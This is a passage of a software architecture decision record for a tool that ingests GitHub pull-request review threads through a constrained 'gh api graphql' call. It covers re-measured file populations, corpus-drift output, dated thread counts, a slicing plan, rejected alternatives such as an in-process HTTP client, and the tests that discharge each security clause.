re-measurement has to satisfy is: movers + history + unrelated = the key's line
count. The counts themselves are the demoted population's, not this record's —
the last annotation and its numbers live in the round-5 record on this PR, which
also found two members the previous annotation had misjudged (a mover filed as
unrelated, a second history line), so the re-measurement judges every line
against the rule rather than trusting a prior split.

The unrelated class is Milestone 7 references to the write path, the ports
register and the corpus seed — different subjects entirely. **Slice 1 dispatches
on the union above**, re-measured at brief time; the unfiltered key is what makes
that re-measurement reproducible, at the cost of a hand pass over 27 lines.

**The #368 / #479 boundary, stated so a third owner-position defect cannot
happen.** [#368](https://github.com/theurian/theurian/issues/368) (open, phase-b)
keeps the six git-native findings-store items ADR-0029's owed table assigns it —
including *a ranked-search surface over findings*.
[#479](https://github.com/theurian/theurian/issues/479) (Milestone 8) owns the
GitHub-API arm: events, threads, comments, resolutions. `review.search` serves
**review evidence**, not findings; `review.findings` keeps serving findings. Two
issues, two sources, two tools, no overlap.

**Milestone 8 is a planned epic, so the class-expansion brake does not bind it.**
Four top-row PRs at full synchronous review weight — this ADR, ingest, land,
serve — is the *plan*, not a class that kept producing siblings. A later session
counting PRs in this milestone should read them against the plan, not against the
three-siblings budget.

**Corpus membership: this PR drifts one anchored twin, and the sentence below is
the checker's output rather than an assertion about it.** An earlier draft asked
the wrong question — its key looked for ADR-0025–0029, the threat model and
`review-knowledge.md` among the anchors, and **never asked about the file this PR
edits**. The right key is the anchored `filePath` list intersected with this PR's
own file set:

```console
$ comm -12 <(git grep -h "filePath:" -- '.theurian/migrations/*.yaml' | awk '{print $2}' | sort -u) \
           <(git diff --name-only origin/main...HEAD | sort)
docs/adr/0004-sqlite-is-a-derived-artifact.md
```

One member — the ADR this PR amends. The checker agrees, and its output is the
claim:

```console
$ uv run --frozen python tools/corpus_drift.py
Corpus drift: drifted -- 1 drifted -- compared 26 anchor(s) across 48 committed migration(s); 0 uncheckable; 22 superseded.
  DRIFT  architecture.sqlite-is-a-derived-artifact: docs/adr/0004-sqlite-is-a-derived-artifact.md now hashes to <digest>, and the corpus pins <digest>
```

(The two `contentSha256` prefixes the checker prints are elided as `<digest>`
above, and only there: they are **content hashes, not commits**, and
`tools/audit/sha_anchors.py` reads any 7–40 hex characters in governed prose as a
commit anchor it must resolve. Everything else in that block is the run's exact
output.)

**The re-seed follows this PR's merge, and cannot precede it.** A twin's
`sourceAnchors[].commitSha` must name a commit that holds the body verbatim, and
`test_every_pinned_body_is_byte_identical_to_its_source_anchor_commit` raises on
an anchor "this complete clone does not contain". Measured: all 7 distinct anchor
commits in the corpus today are ancestors of `origin/main`
(`git merge-base --is-ancestor <sha> origin/main` for each, 7/7). The amended
ADR-0004 exists only on this branch, so the only commit that could be anchored is
one a squash-merge discards — which would turn a working test RED on `main` the
moment this lands. So the re-seed is owed to the change that runs **after** the
squash commit exists, by the standing pattern recorded when the seven twins were
re-seeded on 2026-09-05, and **it is owned by
[#579](https://github.com/theurian/theurian/issues/579)** (open; read on
2026-09-05), sequenced as the first work item after this PR merges. Naming the
owner is the point: an owed item described without a number is the stated-absence
shape this ADR corrects twice elsewhere. CI runs the checker `--advisory`, which
is why this drift does not block, and why saying so here is the only thing that
records it.

`tools/corpus_drift.py` walks the committed migrations and compares each anchor to
its live source, so a new `docs/` file with no twin — ADR-0030 itself — is outside
its population by construction, the same way ADR-0025 through ADR-0029 already
are. Stated because every repo-wide claim in this repository declares which side of
the frozen corpus it stands on.

**Dogfood ground: thin, bot-authored and mutable — not absent.** Two
measurements, each with a bounded population, because the first one's window moves
and a moving window cannot be re-checked later:

| Measurement | Population, bounded | Result |
| :-- | :-- | :-- |
| Design consult, 2026-09-05 (`gh api graphql`, `pullRequests(last: 40, states: MERGED)`) | a moving window, bounded by naming the **merge list** it covered rather than a range: the last 40 commits on `origin/main` at `1fe3302b` carry **38** trailing pull-request refs — 440, 446, 448, 460, 466, 467, 470, 471, 474, 475, 478, 482, 486, 487, 488, 489, 490, 492, 498, 500, 501, 504, 513, 514, 518, 519, 524, 525, 534, 536, 541, 545, 552, 554, 556, 557, 560, 563 (`git log origin/main --format='%s' -40 \| sed -n 's/.*(\(#[0-9 #]*\))$/\1/p' \| awk '{print $NF}'`, taking the **trailing** ref per ADR-0029's rule, so `(#520 #525)` contributes 525 and not 520; two of the forty commits carry no ref) | **0** inline review threads, **0** top-level reviews |
| Adversarial review, 2026-09-05 (REST `pulls` / `comments`), re-run by the orchestrator | keyed by PR number, not by a window: **#12, #132, #224, #352, #569** | **11** inline review threads (#352 ×5, #12 ×2, #224 ×2, #132, #569 ×1 — open at measurement, so a floor rather than a pin; 2 as of 2026-09-07) and **5** `COMMENTED` top-level reviews — every root comment authored by `github-advanced-security[bot]`, one dated 2026-09-05 on the still-open #569 |

**Both figures are dated snapshots, and the thread count moved while this PR was
under review**: a further bot thread landed on the open #569 six minutes after this PR's
round-one fix commit, taking 11 to **12**. The number is therefore written as *11 at the
round-two measurement, 12 shortly after* rather than as a property of the
repository — and the movement is not a nuisance, it is the evidence for the
fixture decision below.

**Re-measured 2026-09-07, and the row's `#569 ×1` is annotated rather than
corrected.** Mend's harness re-ran the by-PR-number population and found #569
carrying **2** inline threads — both authored by `github-advanced-security`, both
dated 2026-09-05 — where the member list reads it as one. The 2026-09-05 figures
stay exactly as they were taken: #569 was **open** when they were, so its member
count was a floor from the moment it was written, and a snapshot that a later
snapshot exceeds is not a snapshot that was wrong. The second thread is
consistent with the one this paragraph already records as arriving mid-round; no
comment id was compared across the two runs, so they are recorded as agreeing
rather than as identified. Discovering record: [PR #595](https://github.com/theurian/theurian/pull/595)'s
body. What this adds to the argument below is a second independent observation of
the same property — the population moves, on an open PR, between one round and
the next — rather than a new number for it.

**Re-measured a third time on 2026-09-11, by comment identity, and #569's count
is now frozen.** `gh api graphql` against
`repository(owner:"theurian", name:"theurian").pullRequest(number:569)` answers
`state: MERGED`, `mergedAt: 2026-09-05T15:55:12Z`, and
`reviewThreads.totalCount: 2` — thread ids `PRRT_kwDOTqMAc86fiBod` and
`PRRT_kwDOTqMAc86fiqjB`, each rooted by `github-advanced-security`, created
`2026-09-05T09:35:33Z` and `2026-09-05T11:13:26Z`. Both root comments predate the
merge, so this is the same pair the 2026-09-07 run counted, now **identified**
rather than merely agreed with, and the pull request is closed so the count can no
longer move. It does not move the 2026-09-05 row, which was a floor taken while
the PR was open; it retires the *uncertainty* in the paragraph above.

**The second measurement falsifies the universal an earlier draft of this section
drew from the first**, which said this repository "cannot exercise thread
ingestion at all". None of those five PRs is in the merge list above: #12, #132,
#224 and #352 are older than every member, and #569 merged on 2026-09-05
**after** the window that list covers — it is not among the 38 refs enumerated
there. (This sentence read "#569 is not merged at all", which was true when it
was written and stopped being true the same day: the merge landed at 15:55Z. The
claim it carries is unchanged, because what the argument needs is that #569 is
outside the merge list, not that it is unmerged.) The narrow 0/0 reading was
true; the universal was not, and it is withdrawn here rather than softened.

What remains true is the ground the fixture decision actually rests on: this
project's review rounds happen in agent transcripts and land as commit trailers —
which is why ADR-0029's arm exists — so the native GitHub-side population is
**thin** (11–12 threads across the repository's whole history), **bot-authored**
(every root comment from one scanner), and **mutable** (it grew by one during a
single review round, on an open PR). Dogfooding on this repository is worth doing
and is not a substitute for a controlled corpus. Recorded so that no completion
claim for Milestone 8 overstates what was exercised.

**So the serve slice's real-run verification data source is decided now, not at
slice 3.** Verification runs against a **named disposable public fixture
repository under the theurian org** — for example `review-ingestion-fixture` —
carrying a planted, frozen PR and thread set; it is created when slice 3's
verification needs it, allowlisted **only in the verification configuration**, and
never in a shipped default. The ground is the population above, and its movement
during this very review is the argument: assertions need data that does not
change under them, and the native threads are thin, bot-authored, and demonstrably
live — one arrived mid-round. The rejected alternative is recorded: an external third-party
public repository, rejected for the same reason one step further out, its content
being owned by someone else entirely.

### Demoted populations

**A design record states decisions; it cannot stay in bijection with a moving
tree.** Four review rounds each found a correct pasted key standing beside a
hand-maintained member list that had gone stale — a mispointed anchor, an unjudged
line, a count under two different units. The lists are therefore **relocated, not
deleted**: each one below keeps its key, its frame and its judgment rule *here*,
and its annotated membership lives in the **slice-1 assignment brief**, where the
standing dispatch rule re-measures it at assignment time rather than trusting a
figure written weeks earlier.

| Demoted population | What stays in this ADR | New home | Re-measured by |
| :-- | :-- | :-- | :-- |
| Flag-sites annotated population (M/N/D per line, and its composition) | the key, both frames, the exclusions with measured drops, the three-class judgment rule | slice-1 assignment brief | the assignment-brief counting rule (CLAUDE.md, *The orchestrator has no reviewer*: a "how many places" claim is answered by a search command with its output pasted into the brief); last full annotation: PR #570 comment 5552854865 |
| Fetch-absence prose population | the key and its stated width, and the binding sequencing (it moves in the same PR as the first spawn site) | slice-1 assignment brief | the same rule |
| Milestone-7 attribution union | the unfiltered key, the three-class rule, and the partition identity (movers + history + unrelated = the key's line count) | slice-1 assignment brief | the same rule |
| `providers.review.repositories` promise population | the key, its recorded limit (it misses the differently-spelled promises), and the commit-split reason | slice-1 assignment brief | the same rule |
| Line-anchored citations converted to quoted sentences | the quoted sentence and its file | — (it travels with the quote) | a quote survives renumbering; a line number does not |

**Rows that quote their anchor sentence carry no line number**, deliberately: this
PR's own owner repoint moved two cited line numbers inside its own branch, which
is the whole argument.

### Slicing plan

| Slice | Contents | Notable ordering |
| :-- | :-- | :-- |
| **1 — ingest** | the allowlist reader **as its own commit** (with the schema-pattern tightening, decision 3); then domain fidelity (decision 5); then the adapter, the ten clause tests, and the document corrections | **The split is justified by a pinned test, not by disjointness** — see the note below, which measures the overlap the earlier draft assumed away |
| **2 — land** | evidence files under `.theurian/review/`, the ingestion-time secret-scan gate, the CLI entry point | The CLI verb is slice 2's to choose; naming one here would assert a command that does not exist |
| **3 — serve** | the SQLite serving store, `review.search`, its wire schema, the capability flag and scope field, and the T-7 / roadmap / `mcp-tools.md` updates that follow from serving | The disclosure round and the two-corpora fixture belong to this slice |

**Why the allowlist reader is its own commit — the real reason, measured.** An
earlier draft said the two commits touch different file sets. **They do not**: of
the 15 files naming `providers.review.repositories`, **11 are also in the
fetch-absence population** at `1fe3302b` (12 on this branch, the twelfth being this
ADR, which is a member of both populations it measures):

```console
$ comm -12 <(git grep -l -i -E "reviewIngestion|nothing (here )?can reach out|no external fetch|contacts no repository|never fetche[sd]|first external fetch" -- . ':!.claude' | sort) \
           <(git grep -l 'providers\.review\.repositories' -- . ':!.claude' | sort) | wc -l
      12
```

The justification is a **pinned test**, not disjointness:
`tests/unit/test_config_key_call_sites.py` asserts by equality that **nothing
reads the key**, so the reader's commit is the one that must flip that pin and
rewrite the sentences resting on it. Bundling it with the adapter would put two
independently-revertable claim flips in one commit. Because the file sets overlap,
the two commits are **sequenced serially in one worktree**, never fanned out.

## Alternatives considered

| Alternative | Why rejected |
| :-- | :-- |
| **An in-process HTTP client (`httpx` plus a token from the environment)** | Three costs at once. It adds a production dependency to a core whose runtime dependency list is six packages, none of them an HTTP client. It puts **token custody** inside Theurian — reading, holding and possibly logging a credential the operator currently keeps in their own credential store. And it creates a **raw-URL surface**, which makes all three of SEC-10's controls live checks that must be built and kept correct. The `gh api graphql` form does not make the SSRF class disappear — run C and runs D–F show the destination moving under a pinned hostname — it removes the *input* those two checks read: there is no URL in the argument vector to apply a scheme allowlist to, and the private-network reach is **reduced** by constructing the environment (clause 4) rather than by inspecting a destination, **with the config-family residuals recorded** (decision 1 derives the four-member divergence class that survives slice 1's pre-spawn refusal). The `gh` spawn trades a process boundary for that, and buys a smaller reduction than an earlier draft of this row claimed. |
| **Inherit the parent environment and scrub the dangerous variables** | A scrub is a blocklist over a set the adapter does not control. Run C measured that `HTTPS_PROXY` moves the request even with `--hostname` pinned, so the blocklist would have to be complete over destination variables, proxy variables, and whatever the next `gh` release reads. Constructing the environment inverts the burden onto a set this project chooses and pins. |
| **`gh api --paginate`** | Whatever the flag follows, the *response* chooses it rather than the adapter — and this design pins no version-specific semantics for it (clause 8 bounds the binary's version, not its behaviour). Excluding the flag is cheaper than characterising it: a GraphQL cursor is an opaque string in a typed variable, so the adapter still decides every destination it reaches. |
| **`gh api repos/{owner}/{repo}/pulls/...` (the REST path form)** | Repository identity would travel in the URL position, where it is string-interpolated into a path. The GraphQL form carries the same identity as typed variables with no path to escape into, which is what makes clause 2 a checkable property rather than a promise about quoting. |
| **Keep the review data under `.theurian/cache/`, as `review-knowledge.md` said before this change** | Upstream review comments are editable and deletable, so a discarded cache entry for a deleted comment is unrecoverable. Calling that a cache asserts a rebuild property GitHub does not provide. |
| **Scan for secrets at index-build time only, in `index build`'s signal mode (land and report, never refuse)** | This was the Codex reader's recommendation, and it was rejected on the source's own premise: `index_secret_scan.py` records rather than refuses because its content is *already in the canonical store and already served*, so refusal "would deny ranking without un-disclosing anything". Pre-landing, refusal genuinely un-discloses — nothing has been written and nothing served — so the `propose accept` gate is the matching one. |
| **Make `resolved_at` required and fill it with the ingestion time or the last comment's time** | The API object carries no resolution timestamp (decision 5's introspection). A required field filled by the adapter is a fabricated measurement that every downstream consumer reads as real. `None` is the honest value for a quantity the provider does not record. |
| **Invent a new tool name for review-evidence search** | `review.search` has been published as planned in `docs/protocol/mcp-tools.md` since before this design. A tool name is a wire contract; adding an eighth name would leave a published one orphaned and make clients choose between them. |
| **Verify the serve slice against an external third-party public repository** | Its content can change or vanish under the assertions, so the harness's ground truth would be owned by someone else. A disposable fixture repository under this project's own org is frozen by construction. |
| **Ingest private repositories in v1, gated by the allowlist alone** | The allowlist decides *which* repository is contacted; it says nothing about whether the material is safe to serve. Private ingestion needs the `securityRelated` marking and the uniform serve refusal ADR-0029 specifies, and building that is a disclosure-class design in its own right — folding it into the first fetch path would ship the transport and the disclosure boundary in one review round. |

## Compliance

**This ADR ships no behaviour, so it has no shipped test to name.** Its
enforcement at design time is the measurements it cites; its enforcement at
implementation time is the tests the slices owe. The names below are the
properties an implementation must pin, not files that exist today — the same
honest split ADR-0029 states for the same reason.

Measured now, and reproducible from this ADR (2026-09-05, `origin/main` @
`1fe3302b`):

- The published `review.*` tool table has **7** rows, one shipped and six
  planned, which is why serving needs no new name:

  ```console
  $ grep -n '^| `review\.' docs/protocol/mcp-tools.md
  352:| `review.findings` | Shipped | Landed `Review-Finding:` trailers, filtered by reviewer, severity, commit or text |
  353:| `review.search` | Planned | Search review history |
  354:| `review.getThread` | Planned | One thread with comments and resolution |
  355:| `review.findSimilar` | Planned | Threads resembling a described situation |
  356:| `review.getDecisions` | Planned | Decisions reached in review |
  357:| `review.generateKnowledgeCandidate` | Planned write-intent | Emit a proposal; no approved-state write |
  358:| `review.listUnresolved` | Planned | Open threads |
  ```

  Slice 3 did what this measurement predicted: the `review.search` row moved from
  *Planned* to *Shipped* in place, and no row was added. The block above is left
  at its own commit, because a measurement re-taken every time the tree moves
  stops being a measurement.

- `ReviewResolution` has **no consumer outside its defining module**: two hits,
  both in `domain/review.py` (`git grep -n "ReviewResolution" --
  packages/theurian-core/src`).
- The core's runtime dependency list is **6** packages, none an HTTP client
  (`packages/theurian-core/pyproject.toml`).
- Three populations slice 1 must move, each with its key in *Dispositions* and
  each a dispatch input to be re-measured then: the **fetch-absence prose**
  (**30** files, wide phrase key), the **`providers.review.repositories`** key
  (**15** files), and the **Milestone-7 attribution** (the demoted union above —
  its numbers live with the annotation, per *Demoted populations*). The first
  two overlap in **12** files on this branch (**11** at
  `1fe3302b`), which is why the allowlist reader's commit is sequenced serially
  before the adapter's rather than fanned out — the split is justified by
  `test_config_key_call_sites.py`'s pinned absence, not by disjointness.
- **This ADR is a member of both prose populations it measures**, which is why
  every one of those counts is stated against a named commit rather than as a
  property of the repository.
- **The scope claim is a stable property, not a snapshot.** "Only paths under
  `docs/`" was true when it was written and false by the next fix commit — a
  branch-scope measurement is invalidated by the commits that answer the review,
  which is what made it wrong for four rounds. What holds for the whole branch and
  keeps holding:

  ```console
  $ git diff origin/main...HEAD --name-only -- ':(glob)packages/*/src/**' 'plugins' 'schemas' | wc -l
         0
  ```

  No shipped source, no plugin, no schema. The branch does touch four non-`docs/`
  files, each non-behavioural and each named here rather than counted:
  `SECURITY.md` (a governed record, decision 3);
  `tests/unit/test_phase0_exit_records.py` (one docstring word, `29`→`30`);
  `tests/unit/test_project_and_traceability.py` (a parametrised illustration
  string, target unchanged — `is_derived` keys on the first path segment); and
  `tools/audit/owner_position_cites.py` (ledger rows and their reasoning, which
  the audit reads as data).

Quoted, not re-run here — **design consult**, 2026-09-05, `gh` 2.86.0: runs A, B
and C; the `PullRequestReviewThread` field list; the observation that
`http_unix_socket` is a configuration key on that version while `api_host` is not;
and the 0/0 thread count over the last-40-merged window. **Round one's adversarial
review**, same date and binary: runs D, E and F, and the by-PR-number thread
population (11 threads across #12, #132, #224, #352, #569, plus 5 top-level
reviews) — run D and the thread population were re-run by the orchestrator and
reproduced. Slice 1 re-runs **D–F** as driving tests — that is where they become controls
instead of quotations. **A–C cannot be re-run in a test**: each one needs a real
outbound request to `api.github.com` or a hostile host, which no suite here makes.
They stay quoted, and they are re-taken **by hand** when clause 8's version floor
moves, since what they measure is a property of the binary.

Owed at implementation, each tied to the slice that discharges it. A slice that
lands moves its own items from *owed* to *landed* here and names the test that
discharges each; an item a slice did **not** reach stays on the list with the
slice that will, and is never quietly dropped.

**Slice 1 — ingest** *(shipped at `7c486588`. The discharges below were filled in
during slice 3 ([#603](https://github.com/theurian/theurian/issues/603)), which
is late: the list stood as *owed* for two slices while the tests existed, and a
list that says "owed" about work that shipped is as wrong as one that says
"landed" about work that did not. Paths are `packages/theurian-core/tests/`, and
every name here was resolved against the tree rather than written from the
slice's own brief. Three items are **not** discharged by a test and say so by
name.)*

- **Landed in slice 1 — ten clause tests**, one per row of decision 1's table.
  Clause 1, the single spawn site:
  `unit/test_network_call_sites.py::test_no_module_outside_the_recorded_spawn_sites_can_start_another_program`
  (the equality pin, grown by one) with
  `::test_the_process_scan_sees_each_spawning_form_and_no_other` as its positive
  control, and
  `unit/test_gh_argument_vector.py::test_only_the_recorded_modules_name_the_spawn_helper_or_the_class_that_calls_it`
  for the second half of the clause. Clause 2, the literal endpoint with
  identity in variables: `::test_the_endpoint_element_is_the_literal_graphql` and
  `::test_no_vector_element_is_built_by_formatting_a_repository_name`. Clause 3,
  the host pin: `::test_the_hostname_is_pinned_in_every_vector_that_makes_a_request`.
  Clause 5, the absolute binary and no shell:
  `::test_the_first_vector_element_is_an_absolute_path` and
  `::test_the_spawn_module_reaches_no_shell`. Clause 6, no `--paginate`:
  `::test_paginate_is_absent_from_every_vector` and
  `::test_a_second_page_changes_only_the_cursor`, with the cursor read itself at
  `integration/test_gh_review_provider.py::test_a_second_page_is_asked_for_with_a_cursor`.
  Clause 7, the timeout and the two caps as named constants:
  `unit/test_gh_argument_vector.py::test_each_recorded_bound_is_the_value_the_prose_names`
  and `::test_every_recorded_limit_has_a_test_side_home`, with the graded stops at
  `integration/test_gh_review_provider.py::test_a_limit_past_the_recorded_cap_stops_before_spawning`,
  `::test_a_response_that_never_stops_paging_is_stopped_by_the_page_cap` and
  `::test_a_thread_past_the_comment_cap_is_reported_not_truncated`, and the
  timeout at
  `integration/test_gh_bounded_read.py::test_a_child_that_never_answers_is_stopped_at_the_recorded_timeout`.
  Clause 8, the version floor:
  `integration/test_gh_review_provider.py::test_a_gh_below_the_floor_is_refused_and_the_message_names_the_floor`.
  Clause 9, the two graded envelopes with the child's stderr contained:
  `::test_no_gh_on_the_path_is_a_graded_refusal_not_a_traceback`,
  `::test_an_unauthenticated_gh_is_a_graded_envelope_carrying_its_own_stderr` and
  `::test_a_failed_query_reports_the_childs_own_words_inside_the_envelope`. Clause
  10, the per-response byte cap and the read shape that makes it real:
  `integration/test_gh_bounded_read.py::test_a_child_that_overruns_the_cap_is_refused_without_waiting_for_it_to_finish`
  — the bounded wait is what separates an incremental read from an accumulating
  one — with `::test_a_child_at_the_cap_exactly_is_read_rather_than_refused` and
  `::test_a_cap_refusal_leaves_no_child_behind`.
- **Landed in slice 1 — clause 4's tests (i), (ii-a) and (ii-b), exactly as
  clause 4 specifies them.** (i) is
  `unit/test_gh_child_environment.py::test_the_child_environment_is_exactly_the_recorded_mapping`,
  written test-side rather than read from the production constant — which is what
  makes it killable — with `::test_the_expected_mapping_can_fail` as its control
  and
  `integration/test_gh_review_provider.py::test_the_child_receives_the_constructed_environment_and_nothing_else`
  observing the same mapping on the far side of the process boundary. (ii-a), the
  refusal driver that needs no `gh`, is
  `::test_a_planted_transport_override_refuses_before_any_binary_probe`. (ii-b),
  the residual demonstration through a test seam, is
  `integration/test_gh_transport_residual.py::test_with_the_refusal_bypassed_the_request_leaves_through_the_socket`
  with `::test_without_the_seam_the_same_fixture_reaches_the_socket_zero_times` as
  the control that makes the zero mean something; only (ii-b) skips, and it
  reports the skip. The rationale lives in clause 4 and is not restated here:
  round two corrected it in the clause and left this bullet carrying the
  superseded version byte-unchanged, which is the two-places class this ADR keeps
  meeting. (An earlier version of this bullet cited "(i)'s companion" as a fourth
  item; the companion is a property of (i)'s form, not a separate test, so the
  citation resolved to nothing.)
- **Landed in slice 1 — the allowlist is consulted before the spawn.**
  `integration/test_gh_review_provider.py::test_an_unallowlisted_repository_starts_no_process`
  asserts the spawn recorder is **empty** rather than that the result was
  filtered; the refusal itself is
  `unit/test_review_allowlist.py::test_an_unlisted_repository_is_refused_with_its_grade`,
  and `::test_an_empty_allowlist_allows_nothing` holds the direction an absent
  list fails in.
- **Landed in slice 1 — a private repository is refused at ingestion.**
  `integration/test_gh_review_provider.py::test_a_private_repository_is_refused_at_ingestion`,
  with `::test_a_repository_that_does_not_resolve_as_public_is_refused` for the
  answer that is neither public nor private and
  `::test_a_private_repository_is_refused_on_the_reviews_read_too` for the second
  read, which would otherwise be a seam the first test never reaches.
- **Landed in slice 1 — a renamed repository is refused.**
  `integration/test_gh_review_provider.py::test_a_rename_redirect_is_refused_rather_than_followed`,
  held from the other side by
  `::test_a_resolved_name_contained_in_the_entry_is_still_a_different_repository`
  and `::test_a_case_difference_is_not_a_rename` — without the second, a check
  that refused every case difference would pass the first while breaking
  ingestion of a correctly allowlisted repository.
- **Landed in slice 1 — evidence paths are containment-safe before the key is
  load-bearing.** The schema-pattern half is
  `unit/test_review_allowlist.py::test_the_pattern_this_module_enforces_is_the_one_the_schema_publishes`
  and `::test_a_traversal_or_malformed_name_is_refused`; the path half is
  `unit/test_project_paths_containment.py::test_every_path_helper_refuses_when_a_committed_symlink_escapes_under_it`,
  whose population is derived rather than listed by
  `::test_the_containment_sweep_covers_every_path_returning_helper`, so
  `ProjectPaths.review` joined that sweep by existing.
- **Landed in slice 1 — `test_network_call_sites.py`'s absence claim is retired
  in the same commit that admits the site.** Same pin as clause 1:
  `unit/test_network_call_sites.py::test_no_module_outside_the_recorded_spawn_sites_can_start_another_program`,
  an equality that fails on an addition *and* a removal, with
  `::test_the_process_scan_sees_each_spawning_form_and_no_other` proving the scan
  can see one. The file's own admission checklist is prose beside the pinned set
  and is not separately held.
- **Landed in slice 1 — a pre-spawn refusal of transport-override keys** in the
  precedence-resolved gh config — best effort, reducing only the accidental
  single-well-formed-file case and leaving decision 1's four-member divergence
  class, with clause 4's tests as its drivers. Its spec: the same precedence chain
  `gh` resolves (empty-string variable treated as absent), and the check runs
  **before** any binary probe.
  `unit/test_gh_transport_guard.py::test_a_planted_transport_override_is_refused_before_anything_is_spawned`
  is the refusal; the precedence chain is `::test_gh_config_dir_wins_over_both_others`,
  `::test_an_empty_gh_config_dir_falls_through_exactly_as_gh_does` and
  `::test_the_override_is_seen_through_every_locator_gh_resolves`; and
  `::test_a_configuration_that_moves_nothing_refuses_nothing` is what stops the
  check from being satisfied by refusing everything.
- **Still owed, and not a test obligation — the known-key set is re-taken
  whenever clause 8's version floor moves.** Member (b) is bounded only by what
  that version of `gh` understands, so nothing in this suite can discharge it: a
  test can only hold the set *this* build looks for, which
  `unit/test_gh_transport_guard.py::test_the_known_key_set_is_what_the_check_looks_for`
  does. The obligation is a hand re-measurement against the new binary, owed by
  whoever raises the floor constant, and it is recorded here rather than dressed
  as discharged.
- **Landed in slice 1, prose with one pinned half — every T-7 sentence is
  rewritten per control**, recording the repository allowlist as **discharged**
  on the `gh` path and private-network rejection as **reduced with its residual
  class named** (decision 1's four-member divergence class), never as discharged,
  with #429 still owning the raw-URL context. The only half a test holds is the
  spawn-site enumeration:
  `unit/test_threat_model_t7_claims.py::test_the_t7_spawn_bullet_names_every_pinned_spawn_site_and_spells_how_many`.
  That the *per-control* rewrite is faithful is a reading, and no mechanical check
  reaches it — said here rather than left to be inferred from a name beside it.
  (The three line-anchored cites this bullet carried — `threat-model.md:6454`,
  `requirements-analysis.md:1352`, `roadmap.md:272` — are dropped under this
  document's own *Demoted populations* rule: a line number does not survive an
  edit to the file above it, and the sentences are findable by the control each
  names.)
- **Landed in slice 1, and discharged by a measurement rather than a test — the
  three populations move in this PR**: the fetch-absence prose, the
  `providers.review.repositories` sentences, and the Milestone-7 attributions.
  Each key was re-run on the branch and its output pasted into
  [PR #583](https://github.com/theurian/theurian/pull/583)'s *Populations,
  re-measured* section, which is the record; nothing in the suite re-runs them,
  and a later drift is caught by the next assignment's re-measurement rather than
  by a RED.
- **Landed in slice 1, pinned in slice 3 — the sites recording the old
  `reviewIngestion` meaning are rewritten** — the key, its exclusions and its
  output are in decision 2 — two slices before the flag flips. Test sites are
  among the movers, one of them a byte-pinned constant, so the sweep is not a
  prose pass. The annotated population and its composition live where the brief
  does (*Demoted populations*), not in a count here that would go stale beside a
  correct key. The sweep left nothing holding the result, which is what slice 3
  added:
  `unit/test_review_ingestion_flag_claims.py::test_the_four_sites_spell_the_never_meant_sentences_one_way`
  holds the four sites' shared sentences against each other, and
  `unit/test_review_ingestion_flag_claims.py::test_each_record_narrates_the_flag_the_capability_dict_publishes` holds each
  narrating record to the era the live flag value selects, with
  `::test_the_docstring_checker_demands_the_other_era_when_the_flag_moves` as its
  control. Its population is **enumerated, not derived**: a ninth narrating record
  would not redden it, and that bound is recorded in the module's own docstring.
- **Half landed in slice 1 — the domain-model break is recorded.** The CHANGELOG
  half landed: `packages/theurian-core/CHANGELOG.md`'s `### Changed` section (the
  level the file actually uses; this item said `#### Changed`) carries two
  `BREAKING` entries naming the old shape and the new one, for `ReviewResolution`
  and for `ReviewEvent`. **The commit half did not.** The merged commit
  `7c486588` records the break as prose inside its body — *"(BREAKING:
  ReviewResolution's field order and optionality — no consumer existed to
  migrate)"* — and carries no `BREAKING CHANGE:` footer; `git log origin/main
  --format='%B' | grep -cE '^BREAKING CHANGE:'` answers **1** across the whole
  history, and it is not this commit. History is not rewritten for it, so what is
  owed is the *next* break on this path taking the trailer, and this item is left
  here saying so rather than marked landed. No test holds either half.

**Slice 2 — land**

Four of the five landed in slice 2 and each names the test that discharges it;
the fifth was **half** discharged there and its second half landed in slice 3,
named in place below. Paths are `packages/theurian-core/tests/`.

- **Landed in slice 2 — a flagged record under `block` never becomes a file.**
  `unit/test_review_landing_gate.py::test_under_block_the_flagged_record_never_becomes_a_file`
  plants a synthetic secret and asserts the file is absent;
  `::test_no_report_line_carries_the_matched_bytes` holds the report to
  identities and a bounded family prefix; and
  `::test_under_block_a_flagged_record_does_not_stop_another_pull_request_landing`
  holds the refusal to one record. That the run *does not read as clean* is the
  CLI's half:
  `integration/test_review_ingest_cli.py::test_block_exits_one_and_the_flagged_unit_is_absent_on_disk`.
- **Landed in slice 2 — `warn` lands and reports; `off` scans nothing.**
  `unit/test_review_landing_gate.py::test_under_warn_the_record_lands_and_every_finding_is_reported`
  and `::test_under_off_the_detector_is_never_called`, the second with its own
  positive control
  (`::test_the_counter_would_have_seen_a_scan_under_the_default_policy`) so that
  "never called" is not satisfied by a detector nothing reaches. The CLI's exit
  codes are `integration/test_review_ingest_cli.py::test_warn_exits_zero_and_still_reports_the_finding`
  and `integration/test_review_ingest_cli.py::test_off_scans_nothing_and_lands_everything`.
- **Landed in slice 2 — the scan reads exactly the author-controlled fields** of
  decision 3's table.
  `unit/test_review_landing_gate.py::test_a_secret_planted_in_any_author_controlled_field_refuses_the_record`
  is parametrised one case per field, so a label and a head branch name are
  driving inputs rather than an argument; the boundary is held from the other
  side by `::test_a_secret_shaped_value_in_a_structural_field_does_not_refuse`
  and `::test_the_url_is_structural_even_though_a_person_can_choose_a_branch_in_it`,
  without which a gate that scanned every string on the object would pass every
  positive case.
- **Half landed in slice 2 — evidence files are the source.** The write→read-back
  half is `unit/test_review_evidence_store.py::test_every_record_kind_reads_back_as_the_object_that_was_written`,
  and the survival half is `::test_a_record_upstream_no_longer_returns_survives_the_refetch`
  with `::test_a_refetch_rewrites_a_record_whose_content_changed_upstream` as the
  positive control that keeps a store writing nothing at all from passing it.
  **The second half landed in slice 3**, which is when it first became
  expressible — there was no derived store to delete until slice 3 built one:
  `integration/test_review_search_rebuild.py::test_a_deleted_store_rebuilds_to_the_same_answers_from_the_same_evidence`
  throws the store away, rebuilds from the files alone and compares the served
  answers, with `::test_two_builds_agree_whatever_order_the_evidence_records_arrived_in`
  and `::test_the_served_order_does_not_depend_on_the_order_records_were_written`
  holding the reproduction against the one input a filesystem is free to vary.
- **Landed in slice 2 — FR-V5, made checkable.**
  `integration/test_review_ingest_is_model_free.py::test_no_callable_in_the_built_pipeline_reaches_a_model`
  walks the built ingest pipeline's object graph in the shape of
  `test_no_registered_tool_can_reach_a_canonical_write`, with
  `::test_the_walk_reaches_the_pipeline_it_claims_to_inspect` proving the walk is
  not vacuous and three planted-model cases
  (`::test_a_model_planted_on_a_service_method_reddens_the_walk` and its two
  siblings) proving it can go RED. Decision 5's "no model exists anywhere in the
  ingest path" is therefore a measured property rather than design intent — with
  the bound that module's docstring states: a provider resolved through a factory
  one level down is invisible to it.

**Slice 3 — serve**

